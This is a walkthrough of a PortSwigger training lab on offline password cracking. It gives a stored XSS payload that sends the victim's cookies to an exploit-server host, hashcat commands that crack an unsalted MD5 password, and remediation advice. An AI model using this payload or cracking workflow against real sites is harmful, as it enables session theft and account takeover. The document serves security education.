# PortSwigger Lab: Offline Password Cracking

| Field | Details |
|---|---|
| **Category** | Authentication |
| **Difficulty** | Practitioner |
| **Tools** | Burp Suite (Proxy, Decoder), exploit server, hashcat |
| **Objective** | Steal Carlos's `stay-logged-in` cookie, crack his password offline, then log in and delete his account |
| **Test Credentials** | `wiener:peter` |
| **Victim Username** | `carlos` |

---

## Overview

The lab stores a password-derived value in the `stay-logged-in` cookie. The cookie is built as follows:

```text
base64(username + ':' + md5(password))
```

Because the password is only protected by an unsalted MD5 hash, anyone who obtains the cookie can recover the password offline by hashing candidate passwords until one matches. The lab also contains a stored XSS vulnerability in the comment feature, which is used to steal the victim's cookie.

The attack has four steps:

1. **Understand the cookie:** Confirm that the cookie contains the username and an MD5 hash of the password.
2. **Steal the cookie:** Use stored XSS in a blog comment to send Carlos's cookie to the exploit server.
3. **Crack the hash offline:** Decode the cookie and recover the password from the MD5 hash.
4. **Delete the account:** Log in as Carlos and delete his account.

> **Screenshot 1:** Burp Proxy showing the `stay-logged-in` cookie in the login response
> ![](screenshots/Pasted%20image%2020261217181137.png)

---

## Step 1: Investigate the Stay-Logged-In Cookie

1. With Burp running, log in as `wiener:peter` and select **Stay logged in**.
2. In **Proxy > HTTP history**, inspect the response to the login request and locate the `stay-logged-in` cookie.
3. Decode the Base64 value in **Decoder**. The decoded value has the form `wiener:<32-character hex string>`, which is consistent with an MD5 hash.

> **Screenshot 2:** Decoded `stay-logged-in` cookie in Burp Decoder
>
> ![](screenshots/Pasted%20image%2020261217181430.png)

4. Log out.

---

## Step 2: Steal Carlos's Cookie with Stored XSS

1. Open the exploit server and note its URL. You will need its hostname for the payload.
2. Open one of the blog posts and submit a comment containing the following payload, replacing `YOUR-EXPLOIT-SERVER-ID` with your exploit server's ID:

```html
<script>document.location='//YOUR-EXPLOIT-SERVER-ID.exploit-server.net/'+document.cookie</script>
```

The comment is stored on the server. When Carlos views the post, his browser runs the script and sends his cookies, including `stay-logged-in`, to the exploit server.

> **Screenshot 3:** Comment form containing the XSS payload
> ![](screenshots/Pasted%20image%2020261217180559.png)

3. On the exploit server, open the **Access log**. Look for a `GET` request from the victim that includes the `stay-logged-in` cookie in the query string.

> **Screenshot 4:** Exploit server access log showing Carlos's request with the cookie
> ![](screenshots/Pasted%20image%2020261217181647.png)

4. Copy the value of `stay-logged-in` from the log.

---

## Step 3: Crack the Password Offline

1. In **Decoder**, Base64-decode the stolen cookie. The result has the form:

```text
carlos:<md5-hash>
```

2. Save the hash to a file, without the username prefix:

```bash
echo "26323c16d5f4dabff3bb136f2460a943" > hash.txt
```

3. Crack the MD5 hash with a wordlist. Hashcat mode `0` targets raw MD5:

```bash
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
```

4. Retrieve the result with `--show` if hashcat has already cracked the hash:

```bash
hashcat -m 0 hash.txt --show
```

The recovered password for Carlos is `onceuponatime`.

> **Screenshot 5:** Hashcat output showing the cracked password
>![](screenshots/Pasted%20image%2020261217182042.png)

**Recovered password for `carlos`:** `onceuponatime`

> **Note:** Online hash lookup services can also reveal common passwords, but offline cracking with a local tool is the method this lab is meant to demonstrate. It also avoids sending real user hashes to third-party services. Never submit real client password hashes to a public lookup site.

---

## Step 4: Log In as Carlos and Delete the Account

1. Log in with `carlos:onceuponatime`.
2. Open **My account**.
3. Click **Delete account** to complete the lab.

> **Screenshot 6:** Carlos's account page with the delete option
> ![](screenshots/Pasted%20image%2020261217182242.png)

It will ask for password so enter the password and click delete.


> **Screenshot 7:** Lab solved banner
>![](screenshots/Pasted%20image%2020261217182321.png)

---

## Key Takeaways

- Storing a password-derived value in a client-side cookie exposes it to anyone who can read that cookie.
- Unsalted MD5 is fast to compute and is quickly reversed for common passwords with wordlists and GPU-based tools.
- Stored XSS can steal cookies from other users, including those that protect persistent sessions.
- Cookies that persist across sessions should be marked `HttpOnly`, so scripts cannot read them.

---

## Remediation

- Do not store password hashes or password-derived values in cookies. Use a long random token stored server-side and bound to the user account.
- If a password hash must be stored, use a slow, salted algorithm such as bcrypt, scrypt, or Argon2.
- Encode user-supplied content on output and apply a strict Content Security Policy to mitigate stored XSS.
- Set `HttpOnly`, `Secure`, and `SameSite` attributes on session and persistent cookies.
- Require re-authentication for sensitive actions such as account deletion.

---

## References

- [PortSwigger: Offline password cracking](https://portswigger.net/web-security/authentication/other-mechanisms/lab-offline-password-cracking)
- [PortSwigger: Authentication](https://portswigger.net/web-security/authentication)
- [OWASP: Password Storage Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html)
- [OWASP: Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html)